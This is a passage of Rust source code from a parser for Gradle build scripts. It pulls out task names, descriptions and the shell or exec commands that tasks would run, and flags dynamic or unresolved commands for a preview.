            if let Some((key, vs, ve)) = split_map_entry(self.tokens, arg_start, arg_end) {
                apply_map_option(self.tokens, key, vs, ve, false, &mut out);
                continue;
            }
            if let Some(range) = extract_closure_arg(self.tokens, arg_start, arg_end) {
                out.body_range = Some(range);
                continue;
            }
            if !saw_positional {
                saw_positional = true;
                out.name = single_static_string(self.tokens, arg_start, arg_end);
            }
        }
        out
    }

    fn emit_groovy_task(&mut self, parsed: ParsedCallArgs, is_left_shift: bool, limit: usize) {
        let mut body = TaskBody {
            description: parsed.map_description,
            description_tainted: parsed.map_description_tainted,
            stops: if parsed.map_has_deps {
                PreviewStops::UNRESOLVED
            } else {
                PreviewStops::default()
            },
            ..TaskBody::default()
        };
        if let Some((b_start, b_end)) = parsed.body_range {
            if is_left_shift {
                self.parse_action_body(b_start, b_end, &mut body.extra_commands, &mut body.stops);
            } else {
                self.parse_task_body(b_start, b_end, parsed.task_type, &mut body);
            }
        }
        self.parse_chained_task_blocks(parsed.task_type, &mut body, limit);
        if let Some(name) = parsed.name {
            self.push_recipe(name, body);
        }
    }

    /// Parses chained `.configure { ... }`, `.doFirst { ... }`, or `.doLast { ... }`
    /// immediately following a task declaration.
    fn parse_chained_task_blocks(
        &mut self,
        task_type: TaskType,
        body: &mut TaskBody,
        limit: usize,
    ) {
        while self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot) {
            let saved = self.pos;
            self.bump(limit);
            let Some(method) = self.peek(limit).and_then(Token::ident_str) else {
                self.pos = saved;
                break;
            };
            match method {
                "configure" => {
                    self.bump(limit);
                    let Some((b_start, b_end)) = self.try_take_action_or_block(limit) else {
                        self.pos = saved;
                        break;
                    };
                    self.parse_task_body(b_start, b_end, task_type, body);
                }
                "doFirst" | "doLast" => {
                    self.bump(limit);
                    let Some((b_start, b_end)) = self.try_take_action_or_block(limit) else {
                        self.pos = saved;
                        break;
                    };
                    self.parse_action_body(
                        b_start,
                        b_end,
                        &mut body.extra_commands,
                        &mut body.stops,
                    );
                }
                "dependsOn" | "setDependsOn" | "finalizedBy" => {
                    self.bump(limit);
                    body.stops.mark(PreviewStops::UNRESOLVED);
                    if self
                        .peek(limit)
                        .is_some_and(|t| t.kind == TokenKind::LParen)
                    {
                        let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
                    }
                }
                _ => {
                    self.pos = saved;
                    break;
                }
            }
        }
    }

    // -----------------------------------------------------------------------
    // Task body & action body extraction
    // -----------------------------------------------------------------------

    fn parse_task_body(
        &mut self,
        start: usize,
        end: usize,
        task_type: TaskType,
        body: &mut TaskBody,
    ) {
        let saved = self.pos;
        self.pos = start;
        let receiver = self.parse_lambda_param(end);

        while self.pos < end {
            self.skip_leading_trivia(end);
            let Some(tok) = self.peek(end) else {
                break;
            };
            let stmt_start = self.pos;

            if matches!(
                tok.ident_str(),
                Some("fun" | "class" | "interface" | "object" | "enum" | "annotation")
            ) {
                self.skip_decl_with_body(end);
            } else if is_control_keyword(tok) {
                let ctrl_start = self.pos;
                self.skip_control_statement(end);
                taint_from_conditional(self.tokens, ctrl_start, self.pos, body);
            } else if self.try_parse_task_body_stmt(receiver, task_type, body, end) {
                // Handled.
            } else {
                self.skip_statement(end);
            }

            if self.pos == stmt_start {
                self.pos = self.pos.saturating_add(1);
            }
        }

        self.pos = saved;
    }

    fn try_parse_task_body_stmt(
        &mut self,
        receiver: Option<&str>,
        task_type: TaskType,
        body: &mut TaskBody,
        limit: usize,
    ) -> bool {
        let saved = self.pos;

        // Check `val/var/def x = <shell/exec call>` or `x = <shell/exec call>`.
        if self.try_parse_assigned_shell_call(&mut body.extra_commands, &mut body.stops, limit) {
            return true;
        }
        self.pos = saved;

        // Check direct shell / exec calls (`exec { ... }`, `providers.exec { ... }`,
        // `'...'.execute()`, `ProcessBuilder(...)`, `Runtime.getRuntime().exec(...)`).
        if self.try_parse_shell_or_exec_expr(&mut body.extra_commands, &mut body.stops, limit) {
            return true;
        }
        self.pos = saved;

        // Strip optional task receiver (`this.`, `it.`, or `<param>.`).
        self.skip_optional_receiver(receiver, limit);
        let Some(name_tok) = self.peek(limit) else {
            self.pos = saved;
            return false;
        };
        let Some(name) = name_tok.ident_str() else {
            self.pos = saved;
            return false;
        };

        match name {
            "description" | "setDescription" => {
                if name == "description"
                    && self.peek_at(1, limit).is_some_and(|t| {
                        matches!(t.kind, TokenKind::Dot | TokenKind::Other('=' | '!'))
                    })
                {
                    self.pos = saved;
                    return false;
                }
                self.bump(limit);
                if let Some(val) = self.parse_single_string_setter(limit) {
                    let trimmed = val.trim();
                    if !trimmed.is_empty() {
                        body.description = Some(trimmed.to_owned());
                    }
                } else {
                    body.description_tainted = true;
                }
                true
            }
            "commandLine" | "setCommandLine" if task_type != TaskType::JavaExec => {
                self.bump(limit);
                let words = self.parse_string_list_setter(limit);
                body.exec_spec.set_command_line(words);
                true
            }
            "executable" | "setExecutable" if task_type == TaskType::Exec => {
                self.bump(limit);
                let exe = self.parse_single_string_setter(limit);
                body.exec_spec.set_executable(exe);
                true
            }
            "args" | "setArgs" if task_type == TaskType::Exec => {
                let is_set = name == "setArgs";
                self.bump(limit);
                let replace = is_set || self.peek(limit).is_some_and(|t| t.kind == TokenKind::Eq);
                let args = self.parse_string_list_setter(limit);
                body.exec_spec.set_args(args, replace);
                true
            }
            "dependsOn" | "setDependsOn" | "finalizedBy" => {
                self.bump(limit);
                body.stops.mark(PreviewStops::UNRESOLVED);
                self.skip_statement(limit);
                true
            }
            "doFirst" | "doLast" => {
                self.bump(limit);
                if let Some((b_start, b_end)) = self.try_take_action_or_block(limit) {
                    self.parse_action_body(
                        b_start,
                        b_end,
                        &mut body.extra_commands,
                        &mut body.stops,
                    );
                    true
                } else {
                    self.pos = saved;
                    false
                }
            }
            _ => {
                self.pos = saved;
                false
            }
        }
    }

    fn parse_action_body(
        &mut self,
        start: usize,
        end: usize,
        commands: &mut Vec<String>,
        stops: &mut PreviewStops,
    ) {
        let saved = self.pos;
        self.pos = start;
        let _ = self.parse_lambda_param(end);

        while self.pos < end {
            self.skip_leading_trivia(end);
            let Some(tok) = self.peek(end) else {
                break;
            };
            let stmt_start = self.pos;

            if matches!(
                tok.ident_str(),
                Some("fun" | "class" | "interface" | "object" | "enum" | "annotation")
            ) {
                self.skip_decl_with_body(end);
            } else if is_control_keyword(tok) {
                stops.mark(PreviewStops::RUNNER_EXPANSION);
                self.skip_control_statement(end);
            } else if self.try_parse_assigned_shell_call(commands, stops, end)
                || self.try_parse_shell_or_exec_expr(commands, stops, end)
            {
                // Handled.
            } else {
                self.skip_statement(end);
            }

            if self.pos == stmt_start {
                self.pos = self.pos.saturating_add(1);
            }
        }

        self.pos = saved;
    }

    fn parse_exec_block(&mut self, start: usize, end: usize) -> Option<String> {
        let saved = self.pos;
        self.pos = start;
        let receiver = self.parse_lambda_param(end);
        let mut spec = ExecSpec::default();

        while self.pos < end {
            self.skip_leading_trivia(end);
            let Some(tok) = self.peek(end) else {
                break;
            };
            let stmt_start = self.pos;

            if is_control_keyword(tok) {
                let ctrl_start = self.pos;
                self.skip_control_statement(end);
                if slice_mentions_exec_prop(self.tokens, ctrl_start, self.pos) {
                    spec.tainted = true;
                }
            } else {
                let before_recv = self.pos;
                self.skip_optional_receiver(receiver, end);
                match self.peek(end).and_then(Token::ident_str) {
                    Some("commandLine" | "setCommandLine") => {
                        self.bump(end);
                        spec.set_command_line(self.parse_string_list_setter(end));
                    }
                    Some("executable" | "setExecutable") => {
                        self.bump(end);
                        spec.set_executable(self.parse_single_string_setter(end));
                    }
                    Some("args" | "setArgs") => {
                        let is_set = self.peek(end).is_some_and(|t| t.is_ident("setArgs"));
                        self.bump(end);
                        let replace =
                            is_set || self.peek(end).is_some_and(|t| t.kind == TokenKind::Eq);
                        spec.set_args(self.parse_string_list_setter(end), replace);
                    }
                    _ => {
                        self.pos = before_recv;
                        self.skip_statement(end);
                    }
                }
            }

            if self.pos == stmt_start {
                self.pos = self.pos.saturating_add(1);
            }
        }

        self.pos = saved;
        spec.render()
    }

    /// Handles `val/var/def x = <shell/exec call>` or `x = <shell/exec call>`.
    fn try_parse_assigned_shell_call(
        &mut self,
        commands: &mut Vec<String>,
        stops: &mut PreviewStops,
        limit: usize,
    ) -> bool {
        let saved = self.pos;
        if self
            .peek(limit)
            .is_some_and(|t| matches!(t.ident_str(), Some("val" | "var" | "def")))
        {
            self.bump(limit);
            if !self.peek(limit).is_some_and(|t| {
                matches!(t.kind, TokenKind::Ident(_) | TokenKind::BacktickIdent(_))
            }) {
                self.pos = saved;
                return false;
            }
            self.bump(limit);
            if self.peek(limit).is_some_and(|t| t.kind == TokenKind::Colon) {
                self.bump(limit);
                self.skip_type_annotation(limit);
            }
        } else if self
            .peek(limit)
            .is_some_and(|t| matches!(t.kind, TokenKind::Ident(_)))
            && self
                .peek_at(1, limit)
                .is_some_and(|t| t.kind == TokenKind::Eq)
        {
            self.bump(limit);
        } else {
            return false;
        }

        if !self.peek(limit).is_some_and(|t| t.kind == TokenKind::Eq) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);

        if self.try_parse_shell_or_exec_expr(commands, stops, limit) {
            return true;
        }
        self.pos = saved;
        false
    }

    fn try_parse_shell_or_exec_expr(
        &mut self,
        commands: &mut Vec<String>,
        stops: &mut PreviewStops,
        limit: usize,
    ) -> bool {
        self.try_parse_exec_call(commands, stops, limit)
            || self.try_parse_groovy_execute(commands, stops, limit)
            || self.try_parse_process_builder(commands, stops, limit)
            || self.try_parse_runtime_exec(commands, stops, limit)
    }

    /// Parses `exec { ... }`, `project.exec { ... }`, `providers.exec { ... }`,
    /// `project.providers.exec { ... }`, and `<ident>.exec { ... }`.
    fn try_parse_exec_call(
        &mut self,
        commands: &mut Vec<String>,
        stops: &mut PreviewStops,
        limit: usize,
    ) -> bool {
        let saved = self.pos;
        let mut saw_exec = false;

        if self.peek(limit).is_some_and(|t| t.is_ident("exec")) {
            self.bump(limit);
            saw_exec = true;
        } else if self.skip_qualified_ident(limit) {
            // Check that the last identifier in the chain was `exec`.
            if let Some(prev_idx) = self.pos.checked_sub(1)
                && self
                    .tokens
                    .get(prev_idx)
                    .is_some_and(|t| t.is_ident("exec"))
            {
                saw_exec = true;
            }
        }

        if !saw_exec {
            self.pos = saved;
            return false;
        }

        let Some((b_start, b_end)) = self.try_take_action_or_block(limit) else {
            self.pos = saved;
            return false;
        };

        if let Some(cmd) = self.parse_exec_block(b_start, b_end) {
            commands.push(cmd);
        } else {
            stops.mark(PreviewStops::RUNNER_EXPANSION);
        }
        // Skip chained calls such as `.standardOutput.asText.get()` or `.assertNormalExitValue()`.
        self.skip_method_chain(limit);
        true
    }

    /// Parses Groovy `'cmd'.execute()` and `['cmd', 'arg'].execute()`.
    fn try_parse_groovy_execute(
        &mut self,
        commands: &mut Vec<String>,
        stops: &mut PreviewStops,
        limit: usize,
    ) -> bool {
        let saved = self.pos;
        let (cmd, dynamic) = match self.peek(limit).map(|t| &t.kind) {
            Some(TokenKind::Str {
                value,
                dynamic: false,
            }) => {
                let trimmed = value.trim().to_owned();
                self.bump(limit);
                ((!trimmed.is_empty()).then_some(trimmed), false)
            }
            Some(TokenKind::Str { dynamic: true, .. }) => {
                self.bump(limit);
                (None, true)
            }
            Some(TokenKind::LBracket) => {
                let Some((open, close)) =
                    self.take_balanced(&TokenKind::LBracket, &TokenKind::RBracket, limit)
                else {
                    self.pos = saved;
                    return false;
                };
                let parsed = parse_static_string_args(self.tokens, open, close)
                    .and_then(|v| format_argv(&v));
                let is_dynamic = parsed.is_none();
                (parsed, is_dynamic)
            }
            _ => return false,
        };

        if !self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);
        if !self.peek(limit).is_some_and(|t| t.is_ident("execute")) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);
        if !self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            self.pos = saved;
            return false;
        }
        let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
        if let Some(cmd) = cmd {
            commands.push(cmd);
        } else if dynamic {
            stops.mark(PreviewStops::RUNNER_EXPANSION);
        }
        self.skip_method_chain(limit);
        true
    }

    /// Parses `[new] [java.lang.]ProcessBuilder(...)[...].start()`.
    fn try_parse_process_builder(
        &mut self,
        commands: &mut Vec<String>,
        stops: &mut PreviewStops,
        limit: usize,
    ) -> bool {
        let saved = self.pos;
        if self.peek(limit).is_some_and(|t| t.is_ident("new")) {
            self.bump(limit);
        }
        if !self.consume_optional_java_lang_ident("ProcessBuilder", limit) {
            self.pos = saved;
            return false;
        }
        if !self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            self.pos = saved;
            return false;
        }
        let Some((open, close)) = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)
        else {
            self.pos = saved;
            return false;
        };
        let argv = parse_string_list_parens(self.tokens, open, close);

        let mut started = false;
        let mut mutated = false;
        while self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot) {
            let chain_saved = self.pos;
            self.bump(limit);
            let Some(method) = self.peek(limit).and_then(Token::ident_str) else {
                self.pos = chain_saved;
                break;
            };
            self.bump(limit);
            if self
                .peek(limit)
                .is_some_and(|t| t.kind == TokenKind::LParen)
            {
                let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
            }
            if method == "start" {
                started = true;
                break;
            }
            if method == "command" {
                mutated = true;
            }
        }

        if started {
            if !mutated && let Some(cmd) = argv.and_then(|v| format_argv(&v)) {
                commands.push(cmd);
            } else {
                stops.mark(PreviewStops::RUNNER_EXPANSION);
            }
            self.skip_method_chain(limit);
            return true;
        }

        self.pos = saved;
        false
    }

    /// Parses `[java.lang.]Runtime.getRuntime().exec(...)`.
    fn try_parse_runtime_exec(
        &mut self,
        commands: &mut Vec<String>,
        stops: &mut PreviewStops,
        limit: usize,
    ) -> bool {
        let saved = self.pos;
        if !self.consume_optional_java_lang_ident("Runtime", limit) {
            self.pos = saved;
            return false;
        }
        if !self.consume_dot_ident("getRuntime", limit) {
            self.pos = saved;
            return false;
        }
        if !self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            self.pos = saved;
            return false;
        }
        let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
        if !self.consume_dot_ident("exec", limit) {
            self.pos = saved;
            return false;
        }
        if !self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            self.pos = saved;
            return false;
        }
        let Some((open, close)) = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)
        else {
            self.pos = saved;
            return false;
        };

        let args = split_top_level_args(self.tokens, open, close);
        if let Some(&(first_start, first_end)) = args.first() {
            let cmd = single_static_string(self.tokens, first_start, first_end)
                .map(|s| s.trim().to_owned())
                .filter(|s| !s.is_empty())
                .or_else(|| {
                    parse_string_array_expr(self.tokens, first_start, first_end)
                        .and_then(|v| format_argv(&v))
                });
            if let Some(cmd) = cmd {
                commands.push(cmd);
            } else {
                stops.mark(PreviewStops::RUNNER_EXPANSION);
            }
        } else {
            stops.mark(PreviewStops::RUNNER_EXPANSION);
        }
        self.skip_method_chain(limit);
        true
    }

    // -----------------------------------------------------------------------
    // Property setters (`description`, `executable`, `commandLine`, `args`)
    // -----------------------------------------------------------------------

    /// Parses `= <str>`, `(<str>)`, or Groovy same-line `<str>`, advancing past
    /// the setter statement. Returns `None` if dynamic or malformed.
    fn parse_single_string_setter(&mut self, limit: usize) -> Option<String> {
        let tok = self.peek(limit)?;
        if tok.kind == TokenKind::Eq {
            self.bump(limit);
            let start = self.pos;
            let end = self.find_expr_end(limit);
            self.pos = end;
            return single_static_string(self.tokens, start, end);
        }
        if tok.kind == TokenKind::LParen {
            let (open, close) =
                self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)?;
            return single_static_string(self.tokens, open, close);
        }
        if !tok.newline_before {
            let start = self.pos;
            let end = self.find_expr_end(limit);
            self.pos = end;
            return single_static_string(self.tokens, start, end);
        }
        None
    }

    /// Parses `commandLine` / `args` in assignment, parenthesized, or Groovy
    /// parenless form. Returns `None` when any element is dynamic or empty.
    fn parse_string_list_setter(&mut self, limit: usize) -> Option<Vec<String>> {
        let tok = self.peek(limit)?;
        if tok.kind == TokenKind::Eq {
            self.bump(limit);
            let start = self.pos;
            let end = self.find_expr_end(limit);
            self.pos = end;
            return parse_string_list_expr(self.tokens, start, end);
        }
        if tok.kind == TokenKind::LParen {
            let (open, close) =
                self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)?;
            return parse_string_list_parens(self.tokens, open, close);
        }
        if !tok.newline_before {
            let start = self.pos;
            let end = self.find_groovy_arg_list_end(limit);
            self.pos = end;
            return parse_string_list_parens(self.tokens, start, end);
        }
        None
    }

    // -----------------------------------------------------------------------
    // Helper combinators
    // -----------------------------------------------------------------------

    fn consume_task_container_prefix(&mut self, scope: Scope<'a>, limit: usize) -> bool {
        let saved = self.pos;
        match scope {
            Scope::TopLevel => {
                self.skip_optional_project_prefix(limit);
                if self.peek(limit).is_some_and(|t| t.is_ident("tasks"))
                    && self
                        .peek_at(1, limit)
                        .is_some_and(|t| t.kind == TokenKind::Dot)
                {
                    self.bump(limit);
                    self.bump(limit);
                    true
                } else {
                    self.pos = saved;
                    false
                }
            }
            Scope::TasksBlock { receiver } => {
                // Inside `tasks { ... }`, accept `register`, `this.register`,
                // `it.register`, `<receiver>.register`, `tasks.register`,
                // or `project.tasks.register`.
                if self.peek(limit).is_some_and(|t| t.is_ident("tasks"))
                    && self
                        .peek_at(1, limit)
                        .is_some_and(|t| t.kind == TokenKind::Dot)
                {
                    self.bump(limit);
                    self.bump(limit);
                    return true;
                }
                if self
                    .peek(limit)
                    .is_some_and(|t| matches!(t.ident_str(), Some("project" | "this")))
                    && self
                        .peek_at(1, limit)
                        .is_some_and(|t| t.kind == TokenKind::Dot)
                    && self.peek_at(2, limit).is_some_and(|t| t.is_ident("tasks"))
                    && self
                        .peek_at(3, limit)
                        .is_some_and(|t| t.kind == TokenKind::Dot)
                {
                    self.bump(limit);
                    self.bump(limit);
                    self.bump(limit);
                    self.bump(limit);
                    return true;
                }
                self.skip_optional_receiver(receiver, limit);
                true
            }
        }
    }

    fn skip_optional_project_prefix(&mut self, limit: usize) {
        if self
            .peek(limit)
            .is_some_and(|t| matches!(t.ident_str(), Some("project" | "this")))
            && self
                .peek_at(1, limit)
                .is_some_and(|t| t.kind == TokenKind::Dot)
        {
            self.bump(limit);
            self.bump(limit);
        }
    }

    fn skip_optional_receiver(&mut self, receiver: Option<&str>, limit: usize) {
        let Some(tok) = self.peek(limit) else {
            return;
        };
        let matches_recv = receiver.map_or_else(
            || matches!(tok.ident_str(), Some("this" | "it")),
            |param| tok.is_ident(param) || tok.is_ident("this"),
        );
        if matches_recv
            && self
                .peek_at(1, limit)
                .is_some_and(|t| t.kind == TokenKind::Dot)
        {
            self.bump(limit);
            self.bump(limit);
        }
    }

    fn consume_optional_java_lang_ident(&mut self, target: &str, limit: usize) -> bool {
        let saved = self.pos;
        if self.peek(limit).is_some_and(|t| t.is_ident("java"))
            && self
                .peek_at(1, limit)
                .is_some_and(|t| t.kind == TokenKind::Dot)
            && self.peek_at(2, limit).is_some_and(|t| t.is_ident("lang"))
            && self
                .peek_at(3, limit)
                .is_some_and(|t| t.kind == TokenKind::Dot)
        {
            self.bump(limit);
            self.bump(limit);
            self.bump(limit);
            self.bump(limit);
        }
        if self.peek(limit).is_some_and(|t| t.is_ident(target)) {
            self.bump(limit);
            return true;
        }
        self.pos = saved;
        false
    }

    fn consume_dot_ident(&mut self, target: &str, limit: usize) -> bool {
        let saved = self.pos;
        if self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot) {
            self.bump(limit);
            if self.peek(limit).is_some_and(|t| t.is_ident(target)) {
                self.bump(limit);
                return true;
            }
        }
        self.pos = saved;
        false
    }

    fn skip_qualified_ident(&mut self, limit: usize) -> bool {
        if !self
            .peek(limit)
            .is_some_and(|t| matches!(t.kind, TokenKind::Ident(_)))
        {
            return false;
        }
        self.bump(limit);
        while self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot)
            && self
                .peek_at(1, limit)
                .is_some_and(|t| matches!(t.kind, TokenKind::Ident(_)))
        {
            self.bump(limit);
            self.bump(limit);
        }
        true
    }

    fn skip_angle_type(&mut self, limit: usize) -> bool {
        if !self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LAngle)
        {
            return false;
        }
        let saved = self.pos;
        let mut depth: usize = 0;
        while let Some(tok) = self.peek(limit) {
            match tok.kind {
                TokenKind::LAngle => {
                    depth = depth.saturating_add(1);
                    if depth > MAX_ANGLE_DEPTH {
                        self.pos = saved;
                        return false;
                    }
                    self.bump(limit);
                }
                TokenKind::RAngle => {
                    depth = depth.saturating_sub(1);
                    self.bump(limit);
                    if depth == 0 {
                        return true;
                    }
                }
                TokenKind::Semicolon | TokenKind::LBrace | TokenKind::RBrace => {
                    self.pos = saved;
                    return false;
                }
                _ => {
                    self.bump(limit);
                }
            }
        }
        self.pos = saved;
        false
    }

    fn skip_type_annotation(&mut self, limit: usize) {
        let _ = self.skip_qualified_ident(limit);
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LAngle)
        {
            let _ = self.skip_angle_type(limit);
        }
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::Other('?'))
        {
            self.bump(limit);
        }
    }

    fn take_balanced(
        &mut self,
        open: &TokenKind,
        close: &TokenKind,
        limit: usize,
    ) -> Option<(usize, usize)> {
        if self.peek(limit).map(|t| &t.kind) != Some(open) {
            return None;
        }
        self.bump(limit);
        let inner_start = self.pos;
        let mut depth: usize = 1;
        while let Some(tok) = self.peek(limit) {
            if &tok.kind == open {
                depth = depth.saturating_add(1);
            } else if &tok.kind == close {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    let inner_end = self.pos;
                    self.bump(limit);
                    return Some((inner_start, inner_end));
                }
            }
            self.bump(limit);
        }
        Some((inner_start, limit))
    }

    fn try_take_trailing_block(&mut self, limit: usize) -> Option<(usize, usize)> {
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LBrace)
        {
            self.take_balanced(&TokenKind::LBrace, &TokenKind::RBrace, limit)
        } else {
            None
        }
    }

    /// Takes `{ ... }`, `({ ... })`, `(Action { ... })`, or `(Action<T> { ... })`.
    fn try_take_action_or_block(&mut self, limit: usize) -> Option<(usize, usize)> {
        if let Some(range) = self.try_take_trailing_block(limit) {
            return Some(range);
        }
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            let saved = self.pos;
            let (open, close) =
                self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)?;
            if let Some(range) = extract_closure_arg(self.tokens, open, close) {
                return Some(range);
            }
            self.pos = saved;
        }
        None
    }

    /// Parses an optional closure parameter header (`{ -> ... }`, `{ t -> ... }`,
    /// `{ Task t -> ... }`, or `{ t: Task -> ... }`) right at the start of a block.
    fn parse_lambda_param(&mut self, limit: usize) -> Option<&'a str> {
        let mut idx = self.pos;
        let mut arrow_idx = None;
        while idx < limit {
            let tok = self.tokens.get(idx)?;
            if idx > self.pos && tok.newline_before {
                return None;
            }
            match tok.kind {
                TokenKind::Arrow => {
                    arrow_idx = Some(idx);
                    break;
                }
                TokenKind::LBrace
                | TokenKind::RBrace
                | TokenKind::LParen
                | TokenKind::RParen
                | TokenKind::Semicolon
                | TokenKind::Eq => return None,
                _ => {
                    idx = idx.saturating_add(1);
                }
            }
        }
        let arrow = arrow_idx?;
        let header_start = self.pos;
        self.pos = arrow.saturating_add(1);

        // Find parameter name before `->`:
        // - `{ -> ... }` => None
        // - `{ t -> ... }` => Some("t")
        // - `{ t: Task -> ... }` => Some("t")
        // - `{ Task t -> ... }` => Some("t")
        let mut before_colon_end = arrow;
        for i in header_start..arrow {
            if self
                .tokens
                .get(i)
                .is_some_and(|t| t.kind == TokenKind::Colon)
            {
                before_colon_end = i;
                break;
            }
        }
        before_colon_end
            .checked_sub(1)
            .filter(|&last| last >= header_start)
            .and_then(|last| self.tokens.get(last))
            .and_then(Token::ident_str)
    }

    /// Finds the end of a Groovy parenless argument list (allows newlines after `,`).
    fn find_groovy_arg_list_end(&self, limit: usize) -> usize {
        let mut idx = self.pos;
        let mut paren_depth: usize = 0;
        let mut bracket_depth: usize = 0;
        let mut brace_depth: usize = 0;

        while let Some(tok) = (idx < limit).then(|| self.tokens.get(idx)).flatten() {
            if paren_depth == 0 && bracket_depth == 0 && brace_depth == 0 && idx > self.pos {
                let prev = idx
                    .checked_sub(1)
                    .and_then(|p| self.tokens.get(p))
                    .map(|t| &t.kind);
                if tok.kind == TokenKind::Semicolon || tok.kind == TokenKind::LeftShift {
                    break;
                }
                if tok.kind == TokenKind::LBrace && prev != Some(&TokenKind::Comma) {
                    break;
                }
                if tok.newline_before
                    && !matches!(
                        prev,
                        Some(TokenKind::Comma | TokenKind::Colon | TokenKind::Dot)
                    )
                    && tok.kind != TokenKind::Dot
                {
                    break;
                }
            }
            match tok.kind {
                TokenKind::LParen => paren_depth = paren_depth.saturating_add(1),
                TokenKind::RParen => paren_depth = paren_depth.saturating_sub(1),
                TokenKind::LBracket => bracket_depth = bracket_depth.saturating_add(1),
                TokenKind::RBracket => bracket_depth = bracket_depth.saturating_sub(1),
                TokenKind::LBrace => brace_depth = brace_depth.saturating_add(1),
                TokenKind::RBrace => {
                    if brace_depth == 0 {
                        break;
                    }
                    brace_depth = brace_depth.saturating_sub(1);
                }
                _ => {}
            }
            idx = idx.saturating_add(1);
        }
        idx
    }

    /// Finds the end of a single expression (stops at newline, `;`, `}`, or EOF
    /// at depth 0 unless continued by `.` or trailing operator).
    fn find_expr_end(&self, limit: usize) -> usize {
        let mut idx = self.pos;
        let mut paren_depth: usize = 0;
        let mut bracket_depth: usize = 0;
        let mut brace_depth: usize = 0;

        while let Some(tok) = (idx < limit).then(|| self.tokens.get(idx)).flatten() {
            if paren_depth == 0 && bracket_depth == 0 && brace_depth == 0 {
                if tok.kind == TokenKind::Semicolon {
                    break;
                }
                if idx > self.pos && tok.newline_before {
                    let prev = idx
                        .checked_sub(1)
                        .and_then(|p| self.tokens.get(p))
                        .map(|t| &t.kind);
                    if !matches!(
                        prev,
                        Some(
                            TokenKind::Dot
                                | TokenKind::Other('+' | '-' | '*' | '/')
                                | TokenKind::Comma
                        )
                    ) && tok.kind != TokenKind::Dot
                    {
                        break;
                    }
                }
            }
            match tok.kind {
                TokenKind::LParen => paren_depth = paren_depth.saturating_add(1),
                TokenKind::RParen => {
                    if paren_depth == 0 {
                        break;
                    }
                    paren_depth = paren_depth.saturating_sub(1);
                }
                TokenKind::LBracket => bracket_depth = bracket_depth.saturating_add(1),
                TokenKind::RBracket => {
                    if bracket_depth == 0 {
                        break;
                    }
                    bracket_depth = bracket_depth.saturating_sub(1);
                }
                TokenKind::LBrace => brace_depth = brace_depth.saturating_add(1),
                TokenKind::RBrace => {
                    if brace_depth == 0 {
                        break;
                    }
                    brace_depth = brace_depth.saturating_sub(1);
                }
                _ => {}
            }
            idx = idx.saturating_add(1);
        }
        idx
    }

    fn skip_method_chain(&mut self, limit: usize) {
        while self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot) {
            self.bump(limit);
            if self
                .peek(limit)
                .is_some_and(|t| matches!(t.kind, TokenKind::Ident(_)))
            {
                self.bump(limit);
            }
            if self
                .peek(limit)
                .is_some_and(|t| t.kind == TokenKind::LParen)
            {
                let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
            }
            if self
                .peek(limit)
                .is_some_and(|t| !t.newline_before && t.kind == TokenKind::LBrace)
            {
                let _ = self.take_balanced(&TokenKind::LBrace, &TokenKind::RBrace, limit);
            }
        }
    }

    fn skip_decl_with_body(&mut self, limit: usize) {
        let start = self.pos;
        while let Some(tok) = self.peek(limit) {
            if self.pos > start && tok.newline_before && tok.kind != TokenKind::LBrace {
                let prev = self.pos.checked_sub(1).and_then(|idx| self.tokens.get(idx));
                let continues = matches!(tok.kind, TokenKind::Colon | TokenKind::Eq)
                    || matches!(tok.ident_str(), Some("where" | "extends" | "implements"))
                    || prev.is_some_and(|p| {
                        matches!(p.kind, TokenKind::Colon | TokenKind::Comma | TokenKind::Eq)
                            || matches!(p.ident_str(), Some("where" | "extends" | "implements"))
                    });
                if !continues {
                    return;
                }
            }
            match tok.kind {
                TokenKind::LBrace => {
                    let _ = self.take_balanced(&TokenKind::LBrace, &TokenKind::RBrace, limit);
                    return;
                }
                TokenKind::Eq => {
                    self.bump(limit);
                    self.skip_statement(limit);
                    return;
                }
                TokenKind::LParen => {
                    let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
                }
                TokenKind::LBracket => {
                    let _ = self.take_balanced(&TokenKind::LBracket, &TokenKind::RBracket, limit);
                }
                TokenKind::Semicolon => {
                    self.bump(limit);
                    return;
                }
                _ => {
                    self.bump(limit);
                }
            }
        }
    }

    fn skip_control_statement(&mut self, limit: usize) {
        let is_do = self.peek(limit).is_some_and(|t| t.is_ident("do"));
        self.bump(limit);
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
        }
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LBrace)
        {
            let _ = self.take_balanced(&TokenKind::LBrace, &TokenKind::RBrace, limit);
            if is_do && self.peek(limit).is_some_and(|t| t.is_ident("while")) {
                self.bump(limit);
                if self
                    .peek(limit)
